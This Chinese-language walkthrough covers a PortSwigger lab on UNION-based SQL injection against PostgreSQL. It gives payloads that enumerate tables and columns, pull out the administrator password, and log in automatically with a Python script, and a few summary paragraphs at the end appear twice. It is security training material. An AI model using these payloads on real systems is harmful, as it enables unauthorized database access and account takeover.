# PortSwigger SQL Injection Lab 5 - non-Oracle 数据库内容列出与自动登录

## 1. 靶场信息

平台：PortSwigger Web Security Academy
模块：SQL Injection
关卡：SQL injection attack, listing the database contents on non-Oracle databases
难度：PRACTITIONER
目标：利用 SQL 注入获取用户表名、列名、用户名和密码，并以 administrator 身份登录。

## 2. 漏洞原理

商品分类筛选参数 category 存在 SQL 注入。后台查询推测为：

SELECT ... FROM products WHERE category = '用户输入'

当前数据库是 PostgreSQL。通过 UNION SELECT 可以联合查询 information_schema，获取数据库名、表名、列名和用户数据。

## 3. 手工验证过程

### 第一步：判断列数

在 Burp Suite 的 Params 面板中，将 category 参数改为：

Pets' order by 2-- -

页面正常显示，说明至少有 2 列。

再改为：

Pets' order by 3-- -

页面返回 500，说明第 3 列不存在，原查询共 2 列。

### 第二步：找回显位

将 category 改为：

Pets' union select 'a','b'-- -

页面回显 a 和 b，说明两列都可以回显。

### 第三步：确认数据库类型与当前库名

MySQL 的 @@version / database() 以及 MSSQL 的 db_name() 均 500，说明不是 MySQL/MSSQL。

再试 PostgreSQL 的 version()：

Pets' union select version(),'b'-- -

页面返回 PostgreSQL 12.22 版本信息，确认数据库为 PostgreSQL。

然后查当前数据库名：

Pets' union select current_database(),'b'-- -

页面显示：

academy_labs

### 第四步：查表名

PostgreSQL 用 information_schema.tables 查 public 下的表名：

Pets' union select string_agg(table_name, ','),'b' from information_schema.tables where table_schema='public'-- -

页面显示：

users_qgbynq,products

### 第五步：查列名

查 users_qgbynq 的列名：

Pets' union select string_agg(column_name, ','),'b' from information_schema.columns where table_name='users_qgbynq'-- -

页面显示：

username_apifvp,password_hmnxto,email

### 第六步：查 administrator 密码

Pets' union select username_apifvp,password_hmnxto from users_qgbynq where username_apifvp='administrator'-- -

页面显示：

administrator
t9m3pgu8mla893g19vaw

### 第七步：登录 administrator

进入 My account，用户名 administrator，密码 t9m3pgu8mla893g19vaw，登录成功后靶场右上角变绿色 Solved。

<img width="2560" height="1600" alt="lab5_web_solved" src="https://github.com/user-attachments/assets/7145c354-261a-4670-a69c-96ff2aaaaf69" />

<img width="2560" height="1600" alt="lab5_burp_admin_password" src="https://github.com/user-attachments/assets/d851896b-cbfc-48c2-a856-667a8c1b31ea" />


## 4. Python 自动化脚本验证

脚本位置：

Security-Scripts/SQLi/sqli-lab-05.py

运行命令：

python sqli-lab-05.py "https://<YOUR-LAB-ID>.web-security-academy.net" "Pets' union select username_apifvp,password_hmnxto from users_qgbynq where username_apifvp='administrator'-- -"

终端输出：

[*] 状态码: 200
[+]SQL注入成功！成功获取数据库内容。

<img width="2560" height="1600" alt="lab5_python_login_success" src="https://github.com/user-attachments/assets/74d343ee-734b-42fd-aaea-5b23fcf7a591" />


## 5. 自动登录闭环

脚本先通过 SQL 注入查询 administrator 密码，再用同一个 requests.Session()：

1. GET /login 获取 CSRF token；
2. POST /login 携带 csrf、username=administrator、password=查到的密码；
3. 检查响应是否出现 "Your username is: administrator" 或 is-solved。

终端输出：

[*] 正在查询 administrator 密码...
[*] 状态码: 200
[+] 提取到 administrator 密码: t9m3pgu8mla893g19vaw
[*] 正在自动登录 administrator...
[+] 登录成功，实验已 Solved。

<img width="2560" height="1600" alt="lab5_python_login_success" src="https://github.com/user-attachments/assets/d22f0b0d-1ebe-4412-a973-0c005a40e2b7" />


这样完成了“注入查密码 → 自动登录 → 验证 Solved”的完整闭环。

## 6. 关键知识点与踩坑总结

non-Oracle 数据库不一定是 MySQL/MSSQL，也可能是 PostgreSQL。
PostgreSQL 查版本用 version()，查当前库名用 current_database()。
PostgreSQL 查表名/列名用 information_schema，不能用 group_concat，可用 string_agg 聚合。
表名和列名是随机后缀，必须从 information_schema 实际查出来，不能猜 username/password。
当前实例分类名是 Pets'，不能套用上一关。
UNION SELECT 列数必须和原查询一致，本关是 2 列。
末尾注释符 -- 后要有空格保护，统一写 -- -。
脚本拼 URL 时 /filter 前必须有斜杠。
PowerShell 传参时不要重复传 URL，只传一个 URL 和一个 payload；否则 sys.argv[1] 和 sys.argv[2] 会错位，脚本虽然状态 200 但注入失败。
脚本只查密码不会让实验 Solved；实验 Solved 需要真正以 administrator 登录。升级脚本用 requests.Session() 保持 Cookie，GET /login 取 CSRF，再 POST /login 完成自动登录。
脚本判断不能只判断 administrator，因为题目提示区本身有该词，需判断状态码 200、排除错误页，并确认商品区出现当前密码字符串或登录后页面出现 Your username is: administrator / is-solved。
PowerShell 传参时不要重复传 URL，只传一个 URL 和一个 payload；否则 sys.argv[1] 和 sys.argv[2] 会错位，脚本虽然状态 200 但注入失败。
脚本只查密码不会让实验 Solved；实验 Solved 需要真正以 administrator 登录。升级脚本用 requests.Session() 保持 Cookie，GET /login 取 CSRF，再 POST /login 完成自动登录。
脚本判断不能只判断 administrator，因为题目提示区本身有该词，需判断状态码 200、排除错误页，并确认商品区出现当前密码字符串或登录后页面出现 Your username is: administrator / is-solved。
